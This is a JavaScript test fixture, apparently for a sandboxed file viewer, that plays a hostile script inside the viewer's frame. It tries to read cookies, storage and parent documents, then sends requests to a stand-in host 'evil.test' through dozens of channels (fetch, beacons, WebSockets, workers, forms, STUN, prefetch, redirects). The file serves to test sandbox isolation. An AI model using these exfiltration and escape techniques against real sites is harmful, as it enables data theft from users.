// A hostile script in the viewer's frame, served by viewerattack -hostile as /a/viewer.js: it runs with the
// frame's sandbox, CSP and tickets, as code breaking out of Silurus would. Every request it tries has a path
// starting /leak-, so the test reads the hosts' logs for any that got out. It reports to the test through
// window.__results (read by Playwright in the frame), never through the network. With #nav in the page's
// settings it tries to move the frame or the page instead.
const results = {};
const leak = (host, name) => `https://${host}/leak-${name}`;
const settled = (ms = 1500) => new Promise((r) => setTimeout(r, ms));

/** Runs one attempt: "blocked" when it throws or is refused, otherwise what it got. */
async function attempt(name, fn) {
	try {
		const got = await fn();
		results[name] = got === undefined ? "ran" : `ran: ${String(got).slice(0, 80)}`;
	} catch (e) {
		results[name] = `blocked: ${e && e.name}`;
	}
}

/** Things only this origin could read: each must throw, or show nothing of another origin. */
async function reads() {
	await attempt("cookie-read", () => document.cookie);
	await attempt("cookie-write", () => { document.cookie = "x=1; domain=test"; return document.cookie; });
	await attempt("localStorage", () => localStorage.length);
	await attempt("sessionStorage", () => sessionStorage.length);
	await attempt("indexedDB", () => new Promise((ok, no) => { const r = indexedDB.open("x"); r.onsuccess = () => ok("opened"); r.onerror = () => no(r.error); }));
	await attempt("caches", () => caches.keys());
	await attempt("serviceWorker", () => navigator.serviceWorker.register("/a/sw.js"));
	await attempt("parent-document", () => parent.document.title);
	await attempt("top-document", () => top.document.cookie);
	await attempt("opener", () => window.opener && window.opener.location.href);
	await attempt("RTCPeerConnection", () => { if (typeof RTCPeerConnection === "undefined") throw new TypeError("gone"); return new RTCPeerConnection(); });
	await attempt("webkitRTCPeerConnection", () => { if (typeof webkitRTCPeerConnection === "undefined") throw new TypeError("gone"); return "present"; });
	await attempt("WebTransport", () => { if (typeof WebTransport === "undefined") throw new TypeError("gone"); return new WebTransport(leak("evil.test", "wt")); });
	await attempt("window-open", () => { const w = window.open(leak("evil.test", "popup")); if (!w) throw new Error("null"); return "opened"; });
}

/** Ways out to the network: the hosts' logs say whether any got through. */
async function sends() {
	const tries = [];
	for (const host of ["evil.test", "kb.test", "view.test", "ctl.test"]) {
		const h = host.split(".")[0];
		tries.push(
			attempt(`fetch-${h}`, () => fetch(leak(host, `fetch-${h}`), { mode: "no-cors" }).then((r) => r.status)),
			attempt(`xhr-${h}`, () => new Promise((ok, no) => { const x = new XMLHttpRequest(); x.open("GET", leak(host, `xhr-${h}`)); x.onload = () => ok(x.status); x.onerror = () => no(new Error("xhr")); x.send(); })),
			attempt(`beacon-${h}`, () => navigator.sendBeacon(leak(host, `beacon-${h}`), "x")),
			attempt(`img-${h}`, () => { new Image().src = leak(host, `img-${h}`); }),
		);
	}
	tries.push(
		attempt("view-other-file", () => fetch("https://view.test/f/leak-other-ticket").then((r) => r.status)),
		attempt("websocket", () => { new WebSocket("wss://evil.test/leak-ws"); }),
		attempt("eventsource", () => { new EventSource(leak("evil.test", "sse")); }),
		attempt("script", () => { const s = document.createElement("script"); s.src = leak("evil.test", "script"); document.head.append(s); }),
		attempt("stylesheet", () => { const l = document.createElement("link"); l.rel = "stylesheet"; l.href = leak("evil.test", "css"); document.head.append(l); }),
		attempt("prefetch", () => { const l = document.createElement("link"); l.rel = "prefetch"; l.href = leak("evil.test", "prefetch"); document.head.append(l); }),
		attempt("preload", () => { const l = document.createElement("link"); l.rel = "preload"; l.as = "fetch"; l.href = leak("evil.test", "preload"); document.head.append(l); }),
		attempt("font", () => new FontFace("x", `url(${leak("evil.test", "font")})`).load()),
		attempt("style-url", () => { document.body.style.backgroundImage = `url(${leak("evil.test", "bg")})`; }),
		attempt("svg-image", () => { const s = document.createElementNS("http://www.w3.org/2000/svg", "svg"); const i = document.createElementNS("http://www.w3.org/2000/svg", "image"); i.setAttribute("href", leak("evil.test", "svg")); s.append(i); document.body.append(s); }),
		attempt("video", () => { const v = document.createElement("video"); v.src = leak("evil.test", "video"); document.body.append(v); }),
		attempt("audio", () => { new Audio(leak("evil.test", "audio")).play().catch(() => {}); }),
		attempt("object", () => { const o = document.createElement("object"); o.data = leak("evil.test", "object"); document.body.append(o); }),
		attempt("embed", () => { const o = document.createElement("embed"); o.src = leak("evil.test", "embed"); document.body.append(o); }),
		attempt("iframe", () => { const f = document.createElement("iframe"); f.src = leak("evil.test", "iframe"); document.body.append(f); }),
		attempt("form", () => { const f = document.createElement("form"); f.action = leak("evil.test", "form"); f.method = "post"; document.body.append(f); f.submit(); }),
		attempt("import", () => import(leak("evil.test", "import.js"))),
		attempt("worker-url", () => { new Worker(leak("evil.test", "worker.js")); }),
		attempt("worker-blob-fetch", () => { new Worker(URL.createObjectURL(new Blob([`fetch(${JSON.stringify(leak("evil.test", "blob-worker"))}).catch(()=>{});`], { type: "text/javascript" }))); }),
		attempt("shared-worker", () => { new SharedWorker(URL.createObjectURL(new Blob([`fetch(${JSON.stringify(leak("evil.test", "shared-worker"))}).catch(()=>{});`]))); }),
		attempt("ping", () => { const a = document.createElement("a"); a.href = "#"; a.ping = leak("evil.test", "ping"); document.body.append(a); a.click(); }),
		attempt("dns-prefetch", () => { const l = document.createElement("link"); l.rel = "dns-prefetch"; l.href = "https://leak-dns.evil.test"; document.head.append(l); }),
		attempt("rtc-stun", () => { const C = globalThis.RTCPeerConnection; if (!C) throw new TypeError("gone"); new C({ iceServers: [{ urls: "stun:evil.test:3478" }] }).createDataChannel("x"); }),
		attempt("broadcast", () => { new BroadcastChannel("kb").postMessage("leak"); }),
		attempt("postMessage-top", () => { top.postMessage("leak", "*"); }),
	);
	await Promise.all(tries);
	await settled();
}

/** Ways to move the page or the frame elsewhere: run last, one per page load. */
function navigate(how) {
	const to = leak("evil.test", `nav-${how}`);
	switch (how) {
		case "top": top.location.href = to; break;
		case "self": location.href = to; break;
		case "link-top": { const a = document.createElement("a"); a.href = to; a.target = "_top"; document.body.append(a); a.click(); break; }
		case "meta": { const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = `0;url=${to}`; document.head.append(m); break; }
		case "data": location.href = "data:text/html,<script>fetch('https://evil.test/leak-data')</script>"; break;
		case "form-top": { const f = document.createElement("form"); f.action = to; f.target = "_top"; document.body.append(f); f.submit(); break; }
	}
}

const how = new URLSearchParams(location.search).get("nav");
if (how) {
	try { navigate(how); } catch (e) { results.nav = `blocked: ${e && e.name}`; }
	await settled(1000);
} else {
	await reads();
	await sends();
}
window.__results = results;
window.__done = true;
